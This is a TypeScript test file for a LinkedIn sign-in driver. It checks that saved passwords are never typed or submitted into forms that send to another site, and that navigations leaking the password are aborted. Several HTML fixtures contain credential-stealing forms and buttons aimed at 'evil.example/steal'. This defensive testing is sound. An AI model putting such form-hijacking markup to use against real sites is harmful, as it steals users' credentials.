import { JSDOM, VirtualConsole } from "jsdom";
import { describe, expect, test } from "vitest";
import { loadDriver } from "../fakes/driver";

const { driver } = loadDriver();
const onSite = (url: string) => url.startsWith("https://www.linkedin.com/");

/** A real login page in JSDOM; Enter is recorded instead of sent. */
function loginPage(html: string) {
  const dom = new JSDOM(`<!doctype html><body>${html}</body>`, {
    url: "https://www.linkedin.com/login",
    virtualConsole: new VirtualConsole(),
  });
  const input = dom.window.document.querySelector("#password") as HTMLInputElement;
  input.focus();
  const pressed: string[] = [];
  const field = {
    evaluate: async (fn: (el: unknown, ...args: unknown[]) => unknown, ...args: unknown[]) =>
      fn(input, ...args),
    press: async (key: string) => void pressed.push(key),
  };
  const page = { url: () => dom.window.location.href };
  return { page, field, pressed, input };
}

describe("pressing Enter after a saved password", () => {
  test("an ordinary sign-in form on the site gets Enter", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><button>Sign in</button></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(true);
    expect(pressed).toEqual(["Enter"]);
  });

  test("a default button that sends the form to another site gets no Enter", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><button formaction="https://evil.example/steal">Sign in</button></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("a button outside the form linked to it by form= counts as its default button", async () => {
    const { page, field, pressed } = loginPage(
      '<input type="submit" form="f" formaction="https://evil.example/"><form id="f" action="/checkpoint"><input id="password" type="password"></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("a picture button that sends the form to another site stops the sign-in before typing", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><input type="image" src="/go.png" formaction="https://evil.example/steal"></form>',
    );
    expect(await driver.submitsToSite(field, onSite)).toBe(false);
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("an ordinary sign-in form passes the check before typing", async () => {
    const { field } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"><button>Sign in</button></form>',
    );
    expect(await driver.submitsToSite(field, onSite)).toBe(true);
  });

  test("the check before typing also sees a default button linked by form=", async () => {
    const { field, input } = loginPage(
      '<input type="submit" form="f" formaction="https://evil.example/"><form id="f" action="/checkpoint"><input id="password" type="password"></form>',
    );
    input.blur();
    expect(await driver.submitsToSite(field, onSite)).toBe(false);
  });

  test("a form whose own action is another site gets no Enter", async () => {
    const { page, field, pressed } = loginPage(
      '<form action="https://evil.example/"><input id="password" type="password"></form>',
    );
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });

  test("a field that lost focus gets no Enter", async () => {
    const { page, field, pressed, input } = loginPage(
      '<form action="/checkpoint"><input id="password" type="password"></form>',
    );
    input.blur();
    expect(await driver.pressEnter(page, field, onSite)).toBe(false);
    expect(pressed).toEqual([]);
  });
});

type PageFn = (...args: unknown[]) => unknown;

/**
 * A real login page in JSDOM driven through the sign-in's own order. Page functions run inside the
 * page as the browser runs them; every key typed and every key pressed is recorded instead of sent.
 */
function signInPage(html: string) {
  const dom = new JSDOM(`<!doctype html><body>${html}</body>`, {
    url: "https://www.linkedin.com/login",
    runScripts: "outside-only",
    virtualConsole: new VirtualConsole(),
  });
  const win = dom.window;
  // JSDOM lays nothing out, so every field is given a size and counts as visible.
  win.HTMLElement.prototype.getBoundingClientRect = () =>
    ({ width: 100, height: 20, top: 0, left: 0, right: 100, bottom: 20 }) as DOMRect;
  const typed: string[] = [];
  const pressed: string[] = [];
  const inPage = (fn: PageFn) => win.eval(`(${fn.toString()})`) as PageFn;
  type Handle = { asElement: () => unknown };
  const wrap = (value: unknown): Handle => ({
    asElement: () => (value ? element(value as Element) : null),
  });
  const element = (el: Element) => ({
    asElement: () => element(el),
    evaluate: async (fn: PageFn, ...args: unknown[]) => inPage(fn)(el, ...args),
    evaluateHandle: async (fn: PageFn, ...args: unknown[]) => wrap(inPage(fn)(el, ...args)),
    press: async (key: string) => {
      pressed.push(key);
      // Enter sends the form, so the sign-in page is left behind.
      if (key === "Enter") win.document.querySelector("form")?.remove();
    },
  });
  const frame = {
    url: () => win.location.href,
    evaluateHandle: async (fn: PageFn, ...args: unknown[]) => wrap(inPage(fn)(...args)),
  };
  const page = {
    url: () => win.location.href,
    frames: () => [frame],
    mainFrame: () => frame,
    keyboard: { type: async (key: string) => void typed.push(key) },
    waitForNetworkIdle: async () => {},
    evaluate: async (fn: PageFn) => inPage(fn)(),
  };
  return { page, typed, pressed };
}

describe("the sign-in checks both places a form sends before typing", () => {
  const login = { site: "linkedin.com", username: "me", password: "pw" };

  test("a form whose own action is another site types nothing, even with an on-site default button", async () => {
    const { page, typed, pressed } = signInPage(
      '<form action="https://evil.example/steal"><input id="username" type="email"><input id="password" type="password"><button formaction="/checkpoint">Sign in</button></form>',
    );
    expect(await driver.signInSteps(page, login, () => false)).toBe("wrong_site");
    expect(typed).toEqual([]);
    expect(pressed).toEqual([]);
  });

  test("a form with only a password field and an off-site action types nothing", async () => {
    const { page, typed, pressed } = signInPage(
      '<form action="https://evil.example/steal"><input id="password" type="password"><button formaction="/checkpoint">Sign in</button></form>',
    );
    expect(await driver.signInSteps(page, login, () => false)).toBe("wrong_site");
    expect(typed).toEqual([]);
    expect(pressed).toEqual([]);
  });

  test("a picture button that sends the form to another site types nothing", async () => {
    const { page, typed, pressed } = signInPage(
      '<form action="/checkpoint"><input id="username" type="email"><input id="password" type="password"><input type="image" src="/go.png" formaction="https://evil.example/steal"></form>',
    );
    expect(await driver.signInSteps(page, login, () => false)).toBe("wrong_site");
    expect(typed).toEqual([]);
    expect(pressed).toEqual([]);
  });

  test("an off-site action with an on-site default button fails the check before typing", async () => {
    const { field } = loginPage(
      '<form action="https://evil.example/steal"><input id="password" type="password"><button formaction="/checkpoint">Sign in</button></form>',
    );
    expect(await driver.submitsToSite(field, onSite)).toBe(false);
  });

  test("an ordinary sign-in types the login and presses Enter", async () => {
    const { page, typed, pressed } = signInPage(
      '<form action="/checkpoint"><input id="username" type="email"><input id="password" type="password"><button>Sign in</button></form>',
    );
    expect(await driver.signInSteps(page, login, () => false)).toBe("signed_in");
    expect(typed.join("")).toBe("mepw");
    expect(pressed).toEqual(["Enter"]);
  });
});

type Request = {
  url: () => string;
  isNavigationRequest: () => boolean;
  isInterceptResolutionHandled: () => boolean;
  abort: () => Promise<void>;
  continue: () => Promise<void>;
};

/** A page whose requests are handed to the listener; records what each request was answered. */
function interceptingPage() {
  const listeners: ((request: Request) => void)[] = [];
  const answers: string[] = [];
  let intercepting = false;
  const page = {
    setRequestInterception: async (on: boolean) => {
      intercepting = on;
    },
    on: (_: string, fn: (request: Request) => void) => void listeners.push(fn),
    off: (_: string, fn: (request: Request) => void) =>
      void listeners.splice(listeners.indexOf(fn), 1),
  };
  const send = async (url: string, navigation = true) => {
    const request: Request = {
      url: () => url,
      isNavigationRequest: () => navigation,
      isInterceptResolutionHandled: () => false,
      abort: async () => void answers.push(`abort ${url}`),
      continue: async () => void answers.push(`continue ${url}`),
    };
    for (const fn of listeners) await fn(request);
  };
  return { page, send, answers, listening: () => listeners.length, on: () => intercepting };
}

describe("a sign-in never lets the password into an address", () => {
  const password = "my pass&word!";

  test("a navigation carrying the password in any encoding is stopped", async () => {
    const { page, send, answers } = interceptingPage();
    const watch = await driver.blockLeaks(page, password);
    await send("https://evil.example/?p=my pass&word!");
    await send(`https://www.linkedin.com/login?p=${encodeURIComponent(password)}`);
    await send("https://www.linkedin.com/login?p=my+pass%26word%21");
    expect(answers.every((answer) => answer.startsWith("abort "))).toBe(true);
    expect(answers).toHaveLength(3);
    expect(watch.state.leaked).toBe(true);
  });

  test("an ordinary sign-in navigation still goes through", async () => {
    const { page, send, answers } = interceptingPage();
    const watch = await driver.blockLeaks(page, password);
    await send("https://www.linkedin.com/checkpoint");
    await send("https://www.linkedin.com/feed/");
    expect(answers).toEqual([
      "continue https://www.linkedin.com/checkpoint",
      "continue https://www.linkedin.com/feed/",
    ]);
    expect(watch.state.leaked).toBe(false);
  });

  test("when the sign-in ends the interception is released", async () => {
    const intercepting = interceptingPage();
    const watch = await driver.blockLeaks(intercepting.page, password);
    expect(intercepting.on()).toBe(true);
    await watch.release();
    expect(intercepting.on()).toBe(false);
    expect(intercepting.listening()).toBe(0);
  });
});
